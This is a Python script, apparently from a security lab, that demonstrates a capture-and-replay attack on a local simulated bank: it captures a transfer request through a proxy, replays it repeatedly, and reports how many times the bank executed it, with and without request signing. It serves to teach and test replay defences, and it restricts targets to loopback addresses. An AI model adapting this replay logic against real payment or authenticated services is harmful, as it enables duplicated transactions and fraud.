
"""Component 3b: capture-and-replay attack demonstration."""
from __future__ import annotations

import argparse
import base64
from pathlib import Path

import requests

from attacker.proxy import DEFAULT_CAPTURE_FILE, load_captures
from client import bank_client
from common.config import BANK_URL
from common.httputil import ensure_loopback_url, local_session


def bank_snapshot(bank_url: str = BANK_URL, account: str = "maliha") -> dict:
    """Read the bank directly, as an observer."""
    with local_session() as session:
        data = session.get(
            f"{bank_url}/balance",
            params={"account": account},
            timeout=5
        ).json()
    return {
        "balance": data["balance"],
        "transaction_count": data["transaction_count"]
    }


def replay_capture(capture: dict) -> requests.Response:
    """Replay the exact captured request."""
    url = ensure_loopback_url(capture["target"]) + capture["path"]
    body = base64.b64decode(capture["body_b64"])

    with local_session() as session:
        return session.request(
            capture["method"],
            url,
            data=body,
            headers=capture["headers"],
            timeout=15,
            allow_redirects=False
        )


def _short(resp: requests.Response, limit: int = 160) -> str:
    text = resp.text.strip().replace("\n", " ")
    return text if len(text) <= limit else text[:limit] + "..."


def run(
    proxy_url: str,
    *,
    sign: bool,
    count: int,
    amount: int,
    sender: str,
    to: str,
    attacker: str,
    memo: str,
    capture_file: Path,
    bank_url: str = BANK_URL,
    quiet: bool = False,
    secret: bytes | None = None
) -> dict:
    say = (lambda *a: None) if quiet else print

    before = bank_snapshot(bank_url, account=sender)
    say(f"Sender: {sender}")
    say(f"Receiver: {to}")
    say(f"Attacker: {attacker}")
    say(f"Amount: {amount}")
    say(f"Bank before: balance={before['balance']} "
        f"transactions={before['transaction_count']}")

    original = bank_client.transfer(
        proxy_url,
        to=to,
        amount=amount,
        sender=sender,
        sign=sign,
        memo=memo,
        secret=secret
    )
    say(f"[client] original request -> HTTP {original.status_code}: "
        f"{_short(original)}")

    capture = load_captures(capture_file)[-1]
    say(f"[attacker] {attacker} captured request "
        f"#{capture['capture_id']}: "
        f"{capture['method']} {capture['target']}{capture['path']} "
        f"nonce={capture['auth_headers'].get('X-RS-Nonce')}")

    attempts = []
    for i in range(1, count + 1):
        resp = replay_capture(capture)
        attempts.append({
            "attempt": i,
            "status": resp.status_code,
            "body": _short(resp, 400)
        })
        say(f"[attacker] replay {i}/{count} -> HTTP "
            f"{resp.status_code}: {_short(resp)}")

    after = bank_snapshot(bank_url, account=sender)
    processed = after["transaction_count"] - before["transaction_count"]

    say(f"Bank after: balance={after['balance']} "
        f"transactions={after['transaction_count']}")
    say(f"=> The bank executed the transfer {processed} time(s); "
        f"sender balance changed by {after['balance'] - before['balance']}.")

    return {
        "original_status": original.status_code,
        "replays": attempts,
        "before": before,
        "after": after,
        "times_processed": processed
    }


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Customizable capture-and-replay demonstration"
    )
    parser.add_argument(
        "--proxy", default="http://127.0.0.1:8080"
    )
    parser.add_argument(
        "--unsigned", action="store_true"
    )
    parser.add_argument(
        "--count", type=int, default=5
    )
    parser.add_argument(
        "--amount", type=int, default=100
    )
    parser.add_argument(
        "--from", dest="sender", default="maliha"
    )
    parser.add_argument(
        "--to", default="maimuna"
    )
    parser.add_argument(
        "--attacker", default="attacker"
    )
    parser.add_argument(
        "--memo", default="legitimate payment"
    )
    parser.add_argument(
        "--capture-file", default=str(DEFAULT_CAPTURE_FILE)
    )
    parser.add_argument(
        "--bank", default=BANK_URL
    )

    args = parser.parse_args()

    if args.count < 0:
        parser.error("--count cannot be negative")
    if args.amount <= 0:
        parser.error("--amount must be positive")

    run(
        ensure_loopback_url(args.proxy),
        sign=not args.unsigned,
        count=args.count,
        amount=args.amount,
        sender=args.sender,
        to=args.to,
        attacker=args.attacker,
        memo=args.memo,
        capture_file=Path(args.capture_file),
        bank_url=ensure_loopback_url(args.bank)
    )


if __name__ == "__main__":
    main()
